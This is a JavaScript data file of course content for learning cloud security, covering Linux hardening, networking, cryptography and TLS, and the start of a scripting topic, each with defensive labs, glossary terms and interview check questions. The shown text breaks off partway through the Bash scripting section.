// Topic content for Foundations and AWS cloud engineering
Object.assign(window.TOPICS = window.TOPICS || {}, {
  "f-linux": {
    "bg": "Most servers on the internet and most virtual machines in AWS run Linux, a free Unix-like operating system first released by Linus Torvalds in 1991. Unix itself came from Bell Labs in the late 1960s, and its ideas (everything is a file, small tools joined by pipes, users and permission bits) still shape Linux today. When an attacker breaks into a cloud workload, they usually land on a Linux shell, and when you investigate, harden or automate that workload, you do it from a Linux shell too. A cloud security engineer who cannot read file permissions, find a running process or check who logged in cannot verify any control they design.",
    "explain": [
      "Linux is the kernel, the core program that talks to the hardware, schedules processes and enforces permissions. A distribution (distro) such as Amazon Linux 2023, Ubuntu or Red Hat Enterprise Linux packages that kernel with a shell, system tools and a package manager. In AWS you will mostly meet Amazon Linux 2023 (which uses the `dnf` package manager) and Ubuntu (which uses `apt`). The commands below work on both unless noted.",
      {
        "h": "Files, users and permissions"
      },
      "Everything on Linux sits in one directory tree starting at `/`. Important places: `/etc` holds configuration, `/var/log` holds logs, `/home` holds user folders, `/tmp` is world-writable scratch space, and `/proc` is a virtual folder that shows live kernel and process information. Every file has an owner user, an owner group and three sets of permission bits: read (r), write (w) and execute (x) for the owner, the group and everyone else.",
      {
        "code": "$ ls -l /etc/shadow /usr/bin/passwd\n----------. 1 root root  812 /etc/shadow\n-rwsr-xr-x. 1 root root 32648 /usr/bin/passwd\n\n$ chmod 640 app.conf      # owner rw, group r, others nothing\n$ chown appuser:appgroup app.conf",
        "lang": "bash"
      },
      "The `s` in `/usr/bin/passwd` is the **setuid** bit: the program runs with the file owner's rights (root) no matter who starts it. Setuid is needed for a few tools, but an unexpected setuid binary is a classic privilege escalation path. The `root` user (user id 0) can do anything, so normal work is done as an ordinary user and elevated with `sudo`, which checks `/etc/sudoers` and logs each use. Password hashes live in `/etc/shadow`, readable only by root.",
      {
        "h": "Processes, services and logs"
      },
      "A process is a running program with a process id (PID), an owner and open files and network sockets. `ps aux` lists processes, `top` shows them live, and `kill` sends them signals. Long-running background programs (daemons) such as the SSH server are managed by **systemd**, the init system that starts first at boot (PID 1).",
      {
        "code": "systemctl status sshd          # is the SSH daemon running?\nsudo systemctl disable --now telnet.socket   # stop and never start again\nss -tulpn                      # which processes listen on which ports\njournalctl -u sshd --since '1 hour ago'      # recent SSH logs\nsudo grep 'Failed password' /var/log/auth.log  # Ubuntu; /var/log/secure on RHEL-family",
        "lang": "bash"
      },
      "As a network engineer you already know ports. `ss -tulpn` joins that knowledge to the host: it shows which program owns each listening port, so you can spot a service that should not be there.",
      {
        "h": "SSH and remote access"
      },
      "SSH (Secure Shell) gives an encrypted remote shell. Use key pairs instead of passwords: the private key stays on your laptop and the public key goes in `~/.ssh/authorized_keys` on the server. In `/etc/ssh/sshd_config`, set `PermitRootLogin no` and `PasswordAuthentication no`, then restart sshd. In AWS you can avoid opening port 22 at all by using AWS Systems Manager Session Manager, which you will meet in the compute topic.",
      {
        "h": "Hardening a server"
      },
      "Hardening means removing everything an attacker could use and configuring the rest safely. The usual checklist comes from the **CIS Benchmarks**, free consensus guides from the Center for Internet Security, with a version for Amazon Linux and Ubuntu. Typical items:",
      {
        "ul": [
          "Patch regularly: `sudo dnf upgrade --security` (Amazon Linux) or `sudo apt update && sudo apt upgrade` (Ubuntu).",
          "Remove or disable services you do not need, and check listening ports with `ss -tulpn`.",
          "Disable root login and password login over SSH.",
          "Keep a host firewall (`firewalld`, `ufw` or `nftables`) even behind a cloud firewall, for defence in depth.",
          "Set strict permissions on sensitive files and look for stray setuid files with `find / -perm -4000 -type f 2>/dev/null`.",
          "Send logs off the box (for example to CloudWatch Logs) so an attacker cannot simply delete them.",
          "Keep SELinux (Red Hat family) or AppArmor (Ubuntu) enabled; they are mandatory access control systems that limit what even a compromised process can do."
        ]
      },
      "Tools for checking: traditionally `lynis` (an open-source audit script) and OpenSCAP (which can score a host against a CIS profile); in AWS, Amazon Inspector scans EC2 for known vulnerabilities and the Systems Manager Patch Manager applies patches at scale. AI assistants are now useful for explaining an unfamiliar log line or drafting a hardening script, but always read and test what they produce before running it as root.",
      {
        "h": "Common mistakes"
      },
      "Running `chmod 777` to make an error go away gives every user write access. Leaving private keys or `.env` files with secrets in home folders lets an attacker who gets any shell read them. Forgetting that `/tmp` is shared lets attackers drop tools there. Running applications as root means one bug gives full control. Finally, many people harden a server by hand once; in the cloud, servers are replaced often, so hardening must be scripted or baked into the machine image, which is why this phase's project asks you to script the checks."
    ],
    "terms": [
      [
        "Kernel",
        "The core of the operating system that manages hardware, memory, processes and permissions. Everything else runs on top of it."
      ],
      [
        "Distribution (distro)",
        "A packaged Linux system: kernel plus shell, tools and a package manager, for example Amazon Linux 2023 or Ubuntu."
      ],
      [
        "Package manager",
        "A tool such as dnf or apt that installs, updates and removes software from trusted repositories, checking signatures."
      ],
      [
        "root",
        "The superuser account with user id 0, which bypasses normal permission checks."
      ],
      [
        "sudo",
        "A command that lets an allowed user run one command with root (or another user's) rights, logging each use."
      ],
      [
        "Permission bits",
        "The read, write and execute flags set separately for a file's owner, its group and all other users."
      ],
      [
        "setuid",
        "A permission bit that makes a program run with its owner's rights rather than the caller's; dangerous if set on the wrong file."
      ],
      [
        "Process / PID",
        "A running program; the PID is the number the kernel uses to identify it."
      ],
      [
        "Daemon",
        "A background process that runs a service, such as sshd for SSH."
      ],
      [
        "systemd",
        "The first process started at boot on most modern distros; it starts, stops and supervises services and collects logs through journald."
      ],
      [
        "SSH",
        "Secure Shell, an encrypted protocol for remote login and file copy, normally on TCP port 22."
      ],
      [
        "Hardening",
        "Reducing a system's attack surface by removing unneeded software and setting secure configuration."
      ],
      [
        "CIS Benchmark",
        "A free, consensus-based secure configuration guide for a specific product, published by the Center for Internet Security."
      ],
      [
        "SELinux / AppArmor",
        "Mandatory access control systems in the kernel that restrict what each program may touch, even if it runs as root."
      ]
    ],
    "lab": {
      "title": "Harden a Linux server and check it",
      "cost": "Free tier",
      "steps": [
        "Practise basics first on OverTheWire Bandit levels 0 to 10 (free, in the browser plus SSH).",
        "In your own AWS account, launch a free-tier eligible Amazon Linux 2023 instance (EC2 console > Launch instance), with a new key pair and a security group allowing SSH only from your own IP (choose 'My IP').",
        "Connect with `ssh -i mykey.pem ec2-user@<public-ip>` and run `ss -tulpn`, `ps aux`, `sudo journalctl -u sshd` to see what is running and who logged in.",
        "Patch it with `sudo dnf upgrade --security -y`.",
        "Edit `/etc/ssh/sshd_config` (or add a file in `/etc/ssh/sshd_config.d/`) to set `PermitRootLogin no` and `PasswordAuthentication no`, then `sudo systemctl restart sshd`.",
        "Find setuid files with `sudo find / -perm -4000 -type f 2>/dev/null` and read what each one is for.",
        "Create a user `appuser`, a file only it can read (`chmod 600`), and confirm `ec2-user` cannot read it without sudo.",
        "Install lynis from its official source or package repository if available for your distro, run `sudo lynis audit system`, and fix two of its suggestions.",
        "Terminate the instance when finished so it does not keep using free-tier hours."
      ],
      "verify": "`sudo sshd -T | grep -E 'permitrootlogin|passwordauthentication'` shows both set to no, password login from another terminal is refused, and your lynis hardening index is higher on the second run than the first."
    },
    "resources": [
      {
        "t": "OverTheWire: Bandit",
        "u": "https://overthewire.org/wargames/bandit/",
        "k": "Lab",
        "free": true
      },
      {
        "t": "Linux roadmap (roadmap.sh)",
        "u": "https://roadmap.sh/linux",
        "k": "Article",
        "free": true
      },
      {
        "t": "What is Amazon Linux 2023?",
        "u": "https://docs.aws.amazon.com/linux/al2023/ug/what-is-amazon-linux.html",
        "k": "Docs",
        "free": true
      },
      {
        "t": "CIS Amazon Linux Benchmarks",
        "u": "https://www.cisecurity.org/benchmark/amazon_linux",
        "k": "Docs",
        "free": true
      },
      {
        "t": "Ubuntu Server documentation",
        "u": "https://ubuntu.com/server/docs",
        "k": "Docs",
        "free": true
      },
      {
        "t": "ArchWiki: Security",
        "u": "https://wiki.archlinux.org/title/Security",
        "k": "Article",
        "free": true
      },
      {
        "t": "The Linux man-pages project",
        "u": "https://man7.org/linux/man-pages/",
        "k": "Docs",
        "free": true
      }
    ],
    "check": [
      {
        "q": "Explain what `-rwsr-x--- root admins` means on a file and why it might worry you.",
        "a": "The owner root can read, write and execute; the s in the owner execute position means setuid, so the program runs as root whoever starts it. Members of the admins group can read and execute it; others have no access. It is a concern because if the program has a bug or lets users run commands, any admins member could become root. I would check whether it is a known system binary and whether the setuid bit is really needed."
      },
      {
        "q": "A server is behaving strangely and you suspect an attacker. What are your first five commands and why?",
        "a": "I would run `who` and `last` to see current and recent logins, `ps auxf` to see the process tree for anything odd, `ss -tulpn` to see listening ports and owning processes, and check auth logs (`journalctl -u sshd` or `/var/log/secure`) for logins from unknown IPs. I would also look at recent changes in `/tmp`, cron jobs and `~/.ssh/authorized_keys`. Before changing anything I would capture output and, in the cloud, take a disk snapshot so evidence is preserved."
      },
      {
        "q": "Why disable SSH password authentication if passwords are strong?",
        "a": "Password login can be brute-forced or sprayed by bots that scan the internet constantly, and passwords get reused or phished. Key-based login needs the private key file, which cannot be guessed. Disabling passwords removes a whole attack class and also stops noisy failed-login traffic. Better still in AWS is closing port 22 and using Session Manager."
      },
      {
        "q": "What is the difference between a host firewall and an AWS security group, and why use both?",
        "a": "A security group is enforced by AWS outside the instance, so an attacker on the box cannot change it without AWS permissions. A host firewall such as nftables runs inside the operating system and can filter more finely, for example per process or per local interface. Using both is defence in depth: if someone misconfigures the security group, the host firewall still blocks traffic, and vice versa."
      },
      {
        "q": "Why should hardening be scripted rather than done by hand in the cloud?",
        "a": "Cloud servers are created and destroyed constantly by Auto Scaling and deployments, so manual changes are lost or applied inconsistently. A script, configuration tool or hardened machine image applies the same settings every time and can be re-run to detect drift. Scripted checks also give evidence for auditors."
      }
    ]
  },
  "f-network": {
    "bg": "Every cloud attack and every cloud defence happens over a network. TCP/IP was designed in the 1970s for a research network where all hosts were trusted, so security was added later in layers such as TLS, firewalls and DNS security extensions. You already work with TCP/IP, DNS and routing in network operations; this topic connects that knowledge to how web traffic works end to end and to what attackers abuse at each layer. In the cloud you cannot plug in a packet tap, so you must reason about flows, ports and names from logs and configuration.",
    "explain": [
      "You already know the basics from operations work, so this topic focuses on the security view of each layer and on HTTP, which you may have touched less.",
      {
        "h": "The layers, from a defender's view"
      },
      "The OSI model has seven layers; the TCP/IP model groups them into four: link, internet (IP), transport (TCP/UDP) and application (HTTP, DNS, SSH). A web request is an HTTP message inside a TLS record inside a TCP segment inside an IP packet. Each layer has its own attacks:",
      {
        "ul": [
          "Link layer: ARP spoofing on a local network, where an attacker answers ARP requests to sit in the middle. Cloud virtual networks do not forward ARP the same way, which removes most of this risk inside a VPC.",
          "IP layer: IP address spoofing, and reconnaissance with ICMP and traceroute.",
          "Transport layer: port scanning (for example with nmap), SYN floods that exhaust connection tables.",
          "Application layer: DNS hijacking, HTTP request smuggling, and most web attacks you will study in the application security phase."
        ]
      },
      {
        "h": "TCP, UDP and ports"
      },
      "TCP opens a connection with a three-way handshake (SYN, SYN-ACK, ACK), numbers every byte and retransmits lost data. UDP just sends datagrams with no handshake, which is faster but easier to spoof because nothing confirms the sender. Ports identify the service: 22 SSH, 53 DNS, 80 HTTP, 443 HTTPS, 3306 MySQL, 5432 PostgreSQL, 3389 RDP. A connection is identified by the 5-tuple: source IP, source port, destination IP, destination port and protocol. AWS VPC Flow Logs record exactly this 5-tuple, so reading them later will feel familiar.",
      "CIDR notation such as `10.0.0.0/16` says how many leading bits are the network part; a /16 holds 65,536 addresses and a /24 holds 256. The private ranges from RFC 1918 (`10.0.0.0/8`, `172.16.0.0/12`, `192.168.0.0/16`) are not routed on the internet, which is why cloud networks use them. `0.0.0.0/0` means every IPv4 address; seeing it as the source in a firewall rule on port 22 or 3389 is one of the most common cloud findings.",
      {
        "h": "DNS"
      },
      "DNS turns names into addresses. Your resolver asks a root server, then the top-level domain server (for `.com`), then the domain's authoritative server, and caches the answer for the record's TTL. Common records: A (IPv4), AAAA (IPv6), CNAME (alias to another name), MX (mail), TXT (free text, used for domain verification and email security), NS (which servers are authoritative).",
      "Security issues: **subdomain takeover**, where a CNAME still points to a deleted cloud resource (for example an S3 website or Elastic Beanstalk name) that an attacker then claims; DNS cache poisoning, countered by DNSSEC signatures; and DNS tunnelling, where malware hides data in DNS queries because DNS is rarely blocked. Amazon Route 53 Resolver DNS Firewall and GuardDuty both look at DNS for this reason.",
      {
        "code": "dig +short www.example.com A\ndig example.com NS\ndig +trace example.com        # follow the delegation from the root",
        "lang": "bash"
      },
      {
        "h": "HTTP"
      },
      "HTTP is a text request and response protocol. A request has a method (GET reads, POST creates, PUT replaces, DELETE removes), a path, headers and an optional body. A response has a status code (2xx success, 3xx redirect, 4xx client error such as 403 Forbidden, 5xx server error), headers and a body. HTTP is stateless, so sites use cookies to remember who you are. HTTPS is HTTP inside TLS, covered in the next topic.",
      {
        "code": "curl -v https://example.com/ \n> GET / HTTP/2\n> Host: example.com\n> User-Agent: curl/8.5.0\n< HTTP/2 200\n< content-type: text/html; charset=UTF-8",
        "lang": "bash"
      },
      "Security-relevant headers include `Host` (which site on a shared server), `Authorization` (credentials), `Cookie`, and response headers like `Strict-Transport-Security` and `Content-Security-Policy`. Proxies and load balancers add `X-Forwarded-For` to pass the original client IP; trusting this header from an untrusted source is a common mistake because clients can forge it.",
      {
        "h": "Tools: then and now"
      },
      "Traditional: `ping`, `traceroute`, `dig`, `nslookup`, `curl`, `nc` (netcat), `tcpdump` and Wireshark for packet capture, nmap for scanning. In AWS: VPC Flow Logs, Reachability Analyzer and Traffic Mirroring replace the physical tap. AI-era: assistants can explain a packet capture or a strange flow-log line, and several SIEMs now summarise network anomalies, but you still need to know what normal looks like to judge their output.",
      {
        "h": "Common mistakes"
      },
      "Treating anything inside the private network as trusted, which is the opposite of zero trust. Opening wide port ranges or `0.0.0.0/0` for convenience. Forgetting that UDP and ICMP exist when writing rules. Leaving dangling DNS records after deleting cloud resources. Trusting client-supplied headers for security decisions."
    ],
    "terms": [
      [
        "OSI / TCP/IP model",
        "Layered descriptions of how network communication is split up; OSI has seven layers, the TCP/IP model four."
      ],
      [
        "Three-way handshake",
        "The SYN, SYN-ACK, ACK exchange that opens a TCP connection."
      ],
      [
        "5-tuple",
        "Source IP, source port, destination IP, destination port and protocol; together they identify one network flow."
      ],
      [
        "CIDR",
        "Classless Inter-Domain Routing notation, such as 10.0.0.0/16, where the number after the slash is how many bits are the network part."
      ],
      [
        "RFC 1918",
        "The standard that reserves private IPv4 ranges (10/8, 172.16/12, 192.168/16) that are not routed on the public internet."
      ],
      [
        "ARP spoofing",
        "Sending fake ARP replies on a local network so traffic for another IP comes to the attacker."
      ],
      [
        "Port scanning",
        "Probing many ports on a host to find which services are listening, for example with nmap."
      ],
      [
        "DNS record types",
        "A for IPv4, AAAA for IPv6, CNAME for aliases, MX for mail, TXT for text, NS for authoritative name servers."
      ],
      [
        "TTL",
        "Time to live; for DNS, how long a resolver may cache an answer."
      ],
      [
        "Subdomain takeover",
        "When a DNS record points at a cloud resource that no longer exists, so an attacker can create that resource and serve content on your name."
      ],
      [
        "DNSSEC",
        "DNS Security Extensions, which add digital signatures to DNS answers so resolvers can detect forged records."
      ],
      [
        "DNS tunnelling",
        "Hiding data or command traffic inside DNS queries and answers to get past firewalls."
      ],
      [
        "HTTP status code",
        "A three-digit number in a response: 2xx success, 3xx redirect, 4xx client error, 5xx server error."
      ],
      [
        "X-Forwarded-For",
        "A header added by proxies to carry the original client IP; it can be forged by clients, so only trust it from your own proxy."
      ]
    ],
    "lab": {
      "title": "Watch a web request at every layer",
      "cost": "Free",
      "steps": [
        "Install Wireshark on your laptop (free, from wireshark.org) if it is not already installed, or use the `tcpdump` already on a Linux box.",
        "Start a capture, then run `curl http://neverssl.com` (a site that deliberately uses plain HTTP) and stop the capture.",
        "Filter `tcp.flags.syn==1` to find the three-way handshake, then `http` to read the plain-text request and response.",
        "Repeat with `curl https://example.com` and note that after the TLS handshake you can only see encrypted application data.",
        "Run `dig +trace example.com` and write down each server in the delegation chain.",
        "Play the free Mess With DNS site (messwithdns.net): create a record and watch the live queries arrive.",
        "Scan only your own machine with `nmap -sT localhost` if nmap is installed, and match each open port to a process with `ss -tulpn` (Linux) or `netstat -ano` (Windows). Never scan systems you do not own."
      ],
      "verify": "You can point to the SYN, SYN-ACK and ACK packets in your capture, read the HTTP Host header in the plain-text request, and explain why the HTTPS capture shows no HTTP text."
    },
    "resources": [
      {
        "t": "MDN: Overview of HTTP",
        "u": "https://developer.mozilla.org/en-US/docs/Web/HTTP/Guides/Overview",
        "k": "Docs",
        "free": true
      },
      {
        "t": "RFC 9110: HTTP Semantics",
        "u": "https://datatracker.ietf.org/doc/html/rfc9110",
        "k": "Docs",
        "free": true
      },
      {
        "t": "RFC 9293: Transmission Control Protocol",
        "u": "https://www.rfc-editor.org/rfc/rfc9293",
        "k": "Docs",
        "free": true
      },
      {
        "t": "Wireshark User's Guide",
        "u": "https://www.wireshark.org/docs/wsug_html_chunked/",
        "k": "Docs",
        "free": true
      },
      {
        "t": "Mess With DNS",
        "u": "https://messwithdns.net/",
        "k": "Lab",
        "free": true
      }
    ],
    "check": [
      {
        "q": "What happens, at each layer, when you type https://shop.example.com in a browser?",
        "a": "The browser asks DNS for the A or AAAA record, using cached answers if the TTL allows. It opens a TCP connection to port 443 with a three-way handshake, then performs a TLS handshake to agree keys and check the certificate. Inside that encrypted channel it sends an HTTP GET with a Host header, and the server returns a status code, headers and HTML. Each step is a place an attacker could interfere: DNS, the network path, the certificate and the application."
      },
      {
        "q": "Explain subdomain takeover and how you would prevent it in AWS.",
        "a": "A record such as a CNAME for promo.example.com points to a cloud resource, for example an S3 website endpoint, that has been deleted. Because those names can be claimed by anyone, an attacker creates a resource with the same name and now serves their content on your domain, which can steal cookies or phish users. Prevention is to delete DNS records in the same change that deletes the resource, manage DNS as code, and regularly scan for dangling records."
      },
      {
        "q": "A security group allows 0.0.0.0/0 on port 3389. Why is this a finding and what would you suggest?",
        "a": "Port 3389 is Windows RDP, and 0.0.0.0/0 means the whole internet can reach it, so bots will brute-force it constantly and any RDP vulnerability is directly exposed. I would restrict the source to a known admin range or remove the rule and use Session Manager or a bastion with MFA. I would also check logs for past login attempts."
      },
      {
        "q": "Why is DNS a favourite channel for malware, and how can a defender spot it?",
        "a": "DNS is allowed out of almost every network because everything needs it, and queries can carry encoded data in subdomain labels. Signs include very long or random-looking subdomains, a high volume of queries to one rare domain and many TXT queries. In AWS, Route 53 Resolver query logs, DNS Firewall and GuardDuty findings help detect it."
      },
      {
        "q": "Why should an application not trust the X-Forwarded-For header blindly?",
        "a": "Any client can send that header with any value, so trusting it lets attackers fake their IP to bypass IP allow lists or poison logs. Applications should only trust the value added by their own load balancer, for example the last entry appended by the ALB, and ignore anything earlier."
      }
    ]
  },
  "f-crypto": {
    "bg": "Cryptography lets two parties keep data secret, detect changes and prove identity over networks they do not control. Modern public-key cryptography began with Diffie and Hellman's 1976 key exchange paper and the RSA algorithm in 1977, and Netscape created SSL in the mid-1990s to make online shopping possible; SSL was later replaced by TLS, now at version 1.3. Weak or misused crypto caused real breaches, from the Heartbleed bug in OpenSSL in 2014 to databases leaked because passwords were stored with fast unsalted hashes. In the cloud almost every control you configure (KMS, HTTPS listeners, S3 encryption, signed API requests) is cryptography underneath, so you must understand what it does and does not protect.",
    "explain": [
      "Cryptography gives four properties: **confidentiality** (only the intended reader can read it), **integrity** (changes are detected), **authentication** (you know who sent it) and **non-repudiation** (the sender cannot later deny it). Different tools give different properties, and most mistakes come from using the wrong tool.",
      {
        "h": "Hashing"
      },
      "A hash function turns any input into a fixed-length digest. It is one-way (you cannot get the input back) and collision-resistant (it is infeasible to find two inputs with the same digest). SHA-256 is the common choice; MD5 and SHA-1 are broken for collision resistance and should not be used for security. Hashes check integrity, for example comparing a downloaded file with its published SHA-256.",
      "Passwords need a different kind of hash: slow and salted. A **salt** is a random value stored with each hash so identical passwords give different hashes and precomputed tables do not work. Use a password hashing algorithm such as Argon2id, scrypt or bcrypt, never plain SHA-256, because fast hashes let attackers test billions of guesses per second on a GPU.",
      {
        "h": "Symmetric and asymmetric encryption"
      },
      "Symmetric encryption uses one shared key to encrypt and decrypt. AES is the standard; use an authenticated mode such as AES-GCM, which also detects tampering. It is fast, so it encrypts the bulk data. The problem is sharing the key safely.",
      "Asymmetric (public-key) encryption uses a key pair: a public key anyone may have and a private key kept secret. RSA and elliptic-curve cryptography (ECC) are the common families. Public keys solve key sharing: Diffie-Hellman key exchange (in its elliptic-curve form, ECDHE) lets two sides agree a shared secret over an open network. Digital signatures work the other way: you sign with the private key, and anyone can verify with the public key, which gives authentication and integrity. SSH keys, code signing and AWS's SigV4 request signing (which uses a symmetric HMAC with your secret key) all rely on these ideas.",
      "In practice systems use **envelope encryption**: data is encrypted with a random data key, and that data key is itself encrypted with a master key held in a key management system. This is exactly how AWS KMS works, covered in the AWS security phase.",
      {
        "h": "Certificates and PKI"
      },
      "A public key alone does not prove who owns it. An X.509 **certificate** binds a public key to a name (such as `www.example.com`) and is signed by a certificate authority (CA). Your browser and operating system ship with a list of trusted root CAs; a server certificate is trusted if it chains up to one of them through intermediate CAs. This whole system is public key infrastructure (PKI). Let's Encrypt made free automated certificates common from 2015 onwards, and AWS Certificate Manager (ACM) issues free public certificates for use on AWS load balancers and CloudFront.",
      {
        "h": "The TLS 1.3 handshake"
      },
      {
        "ul": [
          "ClientHello: the client sends supported cipher suites, a random value and its ECDHE key share, plus the server name it wants (SNI).",
          "ServerHello: the server picks a cipher suite and sends its own key share. Both sides now compute the same shared secret and derive session keys; everything after this is encrypted.",
          "The server sends its certificate chain and a CertificateVerify message, a signature over the handshake made with its private key, proving it owns the certificate.",
          "Both sides send Finished messages (a MAC over the whole handshake) so any tampering is detected. Application data then flows encrypted with AES-GCM or ChaCha20-Poly1305."
        ]
      },
      "Because a fresh ECDHE key is used for each connection, TLS 1.3 gives **forward secrecy**: stealing the server's private key later does not decrypt recorded old traffic. TLS 1.3 needs one round trip versus two for TLS 1.2, and removed old weak options such as RSA key transport, CBC-mode ciphers and SHA-1.",
      {
        "code": "openssl s_client -connect example.com:443 -servername example.com -tls1_3 </dev/null 2>/dev/null | grep -E 'Protocol|Cipher|subject|issuer'\nopenssl x509 -in cert.pem -noout -dates -subject -issuer   # read a certificate\nsha256sum installer.zip                                     # check integrity",
        "lang": "bash"
      },
      {
        "h": "Common mistakes and what is coming"
      },
      "Rolling your own crypto instead of using a vetted library. Hard-coding keys in source code. Disabling certificate verification (`verify=False` in Python requests, `curl -k`) to fix an error, which makes man-in-the-middle attacks trivial. Allowing TLS 1.0 and 1.1 on load balancers. Letting certificates expire, which causes outages. Confusing encoding (Base64) with encryption; Base64 hides nothing.",
      "Looking ahead, large quantum computers would break RSA and ECC, so NIST published its first post-quantum standards (including ML-KEM for key exchange) in 2024, and major TLS libraries and cloud providers are adding hybrid post-quantum key exchange. Attackers can record traffic now and decrypt it later, which is why sensitive organisations are starting this migration early. Tools: `openssl`, Qualys SSL Labs and `testssl.sh` for checking servers; AI assistants can explain a cipher suite string, but verify their claims against the RFC or the library docs."
    ],
    "terms": [
      [
        "Confidentiality, integrity, authentication",
        "Keeping data secret, detecting changes to it, and proving who sent it."
      ],
      [
        "Hash function",
        "A one-way function that maps any input to a fixed-length digest; SHA-256 is a common secure example."
      ],
      [
        "Salt",
        "A random value stored with a password hash so identical passwords produce different hashes."
      ],
      [
        "Argon2id / bcrypt",
        "Deliberately slow password hashing algorithms that make guessing attacks expensive."
      ],
      [
        "AES-GCM",
        "The Advanced Encryption Standard used in Galois/Counter Mode, which encrypts and also detects tampering."
      ],
      [
        "Public and private key",
        "A mathematically linked pair: the public key can be shared, the private key must stay secret."
      ],
      [
        "ECDHE",
        "Elliptic-curve Diffie-Hellman Ephemeral, a key exchange that lets two parties agree a fresh shared secret for each session."
      ],
      [
        "Digital signature",
        "A value made with a private key that anyone with the public key can verify, proving origin and integrity."
      ],
      [
        "HMAC",
        "A hash-based message authentication code: a keyed hash that proves a message came from someone holding the shared key and was not changed."
      ],
      [
        "Envelope encryption",
        "Encrypting data with a data key and then encrypting that data key with a master key."
      ],
      [
        "X.509 certificate",
        "A signed document that binds a public key to an identity such as a domain name."
      ],
      [
        "Certificate authority (CA)",
        "A trusted organisation that signs certificates after checking the requester controls the name."
      ],
      [
        "PKI",
        "Public key infrastructure: the CAs, certificates, trust stores and processes that let strangers trust public keys."
      ],
      [
        "SNI",
        "Server Name Indication, the field in ClientHello naming the site the client wants, so one IP can serve many certificates."
      ],
      [
        "Forward secrecy",
        "A property where compromising a long-term private key does not expose past session keys."
      ]
    ],
    "lab": {
      "title": "Hash, encrypt, sign and inspect TLS with OpenSSL",
      "cost": "Free",
      "steps": [
        "Use any Linux shell (Git Bash on Windows includes `openssl`). Run `echo hello | sha256sum`, then change one letter and compare the digests.",
        "Encrypt a file symmetrically: `openssl enc -aes-256-cbc -pbkdf2 -salt -in notes.txt -out notes.enc` and decrypt it with `-d`. Note that the command-line tool does not support GCM for files, which is one reason real systems use libraries or KMS.",
        "Make a key pair: `openssl genpkey -algorithm ed25519 -out priv.pem` and `openssl pkey -in priv.pem -pubout -out pub.pem`.",
        "Sign and verify: `openssl pkeyutl -sign -inkey priv.pem -rawin -in notes.txt -out sig.bin`, then `openssl pkeyutl -verify -pubin -inkey pub.pem -rawin -in notes.txt -sigfile sig.bin`. Change notes.txt and verify again.",
        "Inspect a real handshake: `openssl s_client -connect github.com:443 -servername github.com` and read the certificate chain, protocol and cipher.",
        "Walk through every byte of a TLS 1.3 connection on tls13.xargs.org.",
        "Test a public site with Qualys SSL Labs (ssllabs.com/ssltest) and read why it gets its grade."
      ],
      "verify": "Signature verification succeeds on the original file and fails after you edit it, and you can name the protocol version, cipher suite and issuing CA from your s_client output."
    },
    "resources": [
      {
        "t": "The Illustrated TLS 1.3 Connection",
        "u": "https://tls13.xargs.org/",
        "k": "Article",
        "free": true
      },
      {
        "t": "RFC 8446: The Transport Layer Security (TLS) Protocol Version 1.3",
        "u": "https://datatracker.ietf.org/doc/html/rfc8446",
        "k": "Docs",
        "free": true
      },
      {
        "t": "OWASP Cryptographic Storage Cheat Sheet",
        "u": "https://cheatsheetseries.owasp.org/cheatsheets/Cryptographic_Storage_Cheat_Sheet.html",
        "k": "Docs",
        "free": true
      },
      {
        "t": "How It Works - Let's Encrypt",
        "u": "https://letsencrypt.org/how-it-works/",
        "k": "Docs",
        "free": true
      },
      {
        "t": "Qualys SSL Labs Server Test",
        "u": "https://www.ssllabs.com/ssltest/",
        "k": "Tool",
        "free": true
      },
      {
        "t": "The Cryptopals Crypto Challenges",
        "u": "https://cryptopals.com/",
        "k": "Lab",
        "free": true
      },
      {
        "t": "NIST Post-Quantum Cryptography project",
        "u": "https://csrc.nist.gov/projects/post-quantum-cryptography",
        "k": "Docs",
        "free": true
      }
    ],
    "check": [
      {
        "q": "Walk me through a TLS 1.3 handshake.",
        "a": "The client sends ClientHello with its cipher suites, random value, SNI and an ECDHE key share. The server replies with ServerHello and its key share, so both sides derive the same session keys and the rest is encrypted. The server sends its certificate chain and a CertificateVerify signature proving it holds the private key, then both send Finished MACs over the transcript. Data then flows with an AEAD cipher such as AES-GCM, and forward secrecy holds because the ECDHE keys are ephemeral."
      },
      {
        "q": "A developer stores passwords as SHA-256 hashes. What is wrong and what should they do?",
        "a": "SHA-256 is designed to be fast, so a leaked table can be attacked with billions of guesses per second, and without a salt, identical passwords produce identical hashes. They should use a slow, salted password hashing function such as Argon2id, scrypt or bcrypt with a tuned work factor, and rehash on next login to migrate existing users."
      },
      {
        "q": "What is the difference between encryption, hashing and encoding?",
        "a": "Encryption is reversible with a key and gives confidentiality. Hashing is one-way and gives an integrity fingerprint, or with salt and slowness, safe password storage. Encoding such as Base64 is a reversible format change with no key and gives no security at all; anyone can decode it."
      },
      {
        "q": "Your team adds `verify=False` to a Python script because of a certificate error. What do you do?",
        "a": "I would remove it, because it disables certificate checking and lets anyone on the path impersonate the server. Then I would find the real cause: often a missing intermediate certificate, a corporate proxy CA that needs adding to the trust store, an expired certificate or a wrong hostname. Fixing the trust store or the certificate keeps the protection."
      },
      {
        "q": "Why does forward secrecy matter if the server's private key is well protected?",
        "a": "Keys do leak, through bugs like Heartbleed, insider theft or poor backups. Without forward secrecy, anyone who recorded past traffic could decrypt all of it with the leaked key. With ephemeral key exchange, each session's keys are discarded, so a later key compromise exposes only future sessions until the key is replaced."
      }
    ]
  },
  "f-scripting": {
    "bg": "Cloud security is too large to do by hand: one company may have hundreds of accounts, thousands of buckets and millions of log lines a day. Bash, created in 1989 for the GNU project, is the glue language of Linux servers, and Python, first released in 1991, became the main language of security tooling and cloud automation because it is readable and has libraries for everything, including Boto3, the official AWS SDK. Most open-source cloud security tools (Prowler, ScoutSuite, Pacu, Checkov) are written in Python. Interviewers for cloud security roles routinely ask candidates to write or read a short script that, for example, finds public buckets or parses logs.",
    "explain": [
      "You do not need to be a software engineer, but you must be able to automate a check, parse output and read other people's tools. Use Bash for short command chains on a server and Python for anything with logic, loops over many resources or JSON handling.",
      {
        "h": "Bash essentials"
      },
      "A Bash script is a list of shell commands. Start every script with a shebang line and safe settings. `set -euo pipefail` makes the script stop on an error, on an unset variable and on a failure anywhere in a pipe, instead of carrying on silently.",
      {
        "code": "#!/usr/bin/env bash\nset -euo pipefail\n\n# Count failed SSH logins per source IP\nLOG=${1:-/var/log/secure}\ngrep 'Failed password' \"$LOG\" \\\n  | grep -oE 'from [0-9.]+' \\\n  | awk '{print $2}' \\\n  | sort | uniq -c | sort -rn | head -10",
        "lang": "bash"
      },
